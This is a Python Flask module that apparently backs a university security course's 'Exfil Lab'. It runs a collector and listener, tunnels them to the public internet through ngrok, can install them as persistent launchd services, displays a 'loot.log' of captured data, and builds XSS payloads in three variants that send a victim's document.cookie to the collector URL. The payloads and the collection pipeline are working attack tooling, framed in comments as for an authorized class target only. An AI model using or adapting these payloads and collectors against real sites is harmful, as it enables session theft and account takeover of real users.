"""Exfil Lab: collector/listener (app- or launchd-supervised), ngrok tunnel,
live loot.log viewer, and the XSS/cookie-exfil payload builder.

collector.py / listener.py bind 0.0.0.0 (as the class scripts do) so they are
reachable through an ngrok tunnel. The UI warns when a service is exposed.
"""
import os

import requests
from flask import jsonify, request

import config
import db
import jobs
import logging_util as L
import services

SCRIPTS = {"collector": config.COLLECTOR_SCRIPT, "listener": config.LISTENER_SCRIPT}
PORTS = {"collector": config.COLLECTOR_PORT, "listener": config.LISTENER_PORT}


def _start_app_mode(svc):
    existing = jobs.find_running(svc)
    if existing:
        return {"already_running": True, "job_id": existing["id"], "pid": existing["pid"]}
    cmd = [config.VENV_PYTHON, SCRIPTS[svc]]
    job_id = jobs.start(svc, cmd, cwd=config.CSCI_DIR, target=f"0.0.0.0:{PORTS[svc]}",
                        meta={"port": PORTS[svc], "supervised": "app"})
    return {"job_id": job_id, "port": PORTS[svc], "supervised": "app"}


def register(app):
    @app.post("/api/exfil/<svc>/start")
    def svc_start(svc):
        if svc not in SCRIPTS:
            return jsonify(error="unknown service"), 404
        b = request.get_json(force=True, silent=True) or {}
        supervised = b.get("supervised", "app")
        if supervised == "launchd":
            if not b.get("authorized"):
                return jsonify(error="installing an always-on service requires authorized=true."), 400
            res = services.install(svc)
            L.log("info", f"launchd install {svc}: {res}")
            return (jsonify(res), 200 if res.get("ok") else 400)
        res = _start_app_mode(svc)
        L.log(svc, f"started {svc} (app mode): {res}")
        return jsonify(res)

    @app.post("/api/exfil/<svc>/stop")
    def svc_stop(svc):
        if svc not in SCRIPTS:
            return jsonify(error="unknown service"), 404
        b = request.get_json(force=True, silent=True) or {}
        if b.get("supervised") == "launchd":
            res = services.uninstall(svc)
            L.log("info", f"launchd uninstall {svc}: {res}")
            return jsonify(res)
        row = jobs.find_running(svc)
        if not row:
            return jsonify(stopped=False, note="no running app-mode job")
        return jsonify(jobs.stop(row["id"]))

    @app.get("/api/exfil/<svc>/state")
    def svc_state(svc):
        if svc not in SCRIPTS:
            return jsonify(error="unknown service"), 404
        app_job = jobs.find_running(svc)
        return jsonify(service=svc, port=PORTS[svc],
                       app=({"job_id": app_job["id"], "pid": app_job["pid"]} if app_job else None),
                       launchd=services.state(svc))

    @app.get("/api/exfil/loot")
    def loot():
        """Tail loot.log (replaces pageDOM.sh)."""
        if not os.path.isfile(config.LOOT_LOG):
            return jsonify(lines=[], note="loot.log does not exist yet")
        with open(config.LOOT_LOG, errors="replace") as f:
            lines = f.read().splitlines()
        n = int(request.args.get("tail", 200))
        return jsonify(lines=lines[-n:], total=len(lines), path=config.LOOT_LOG)

    @app.post("/api/exfil/ngrok/start")
    def ngrok_start():
        b = request.get_json(force=True, silent=True) or {}
        port = int(b.get("port", config.COLLECTOR_PORT))
        existing = jobs.find_running("ngrok")
        if existing:
            job_id = existing["id"]
        else:
            job_id = jobs.start("ngrok", ["ngrok", "http", str(port)], target=f"localhost:{port}",
                                meta={"port": port})
        # read public URL from ngrok's local API (give it a moment)
        import time as _t
        url = None
        for _ in range(10):
            try:
                tunnels = requests.get(config.NGROK_API, timeout=2).json().get("tunnels", [])
                if tunnels:
                    url = tunnels[0].get("public_url")
                    break
            except Exception:
                pass
            _t.sleep(0.5)
        if url:
            import json
            row = db.query_one("SELECT meta_json FROM jobs WHERE id=?", (job_id,))
            meta = json.loads(row["meta_json"] or "{}")
            meta["public_url"] = url
            db.update("jobs", job_id, meta_json=db.j(meta))
            L.log("ngrok", f"tunnel up: {url} -> localhost:{port}", job_id=job_id)
        return jsonify(job_id=job_id, public_url=url, port=port)

    @app.post("/api/exfil/ngrok/stop")
    def ngrok_stop():
        row = jobs.find_running("ngrok")
        if not row:
            return jsonify(stopped=False, note="no ngrok job running")
        return jsonify(jobs.stop(row["id"]))

    @app.post("/api/exfil/payload")
    def payload():
        """Build an XSS cookie-exfil payload pointing at the collector URL.
        For authorized lab use against the class snackoverflow target only."""
        b = request.get_json(force=True, silent=True) or {}
        base = (b.get("collector_url") or f"http://localhost:{config.COLLECTOR_PORT}").rstrip("/")
        kind = b.get("kind", "img")
        if kind == "img":
            snippet = f"<img src=x onerror=\"this.src='{base}/?c='+encodeURIComponent(document.cookie)\">"
        elif kind == "fetch":
            snippet = f"<script>fetch('{base}/?c='+encodeURIComponent(document.cookie))</script>"
        else:
            snippet = f"<script>new Image().src='{base}/?c='+encodeURIComponent(document.cookie)</script>"
        L.log("info", f"built {kind} exfil payload -> {base}")
        return jsonify(payload=snippet, collector_url=base, kind=kind,
                       note="Authorized CSCI 3403 lab use only.")
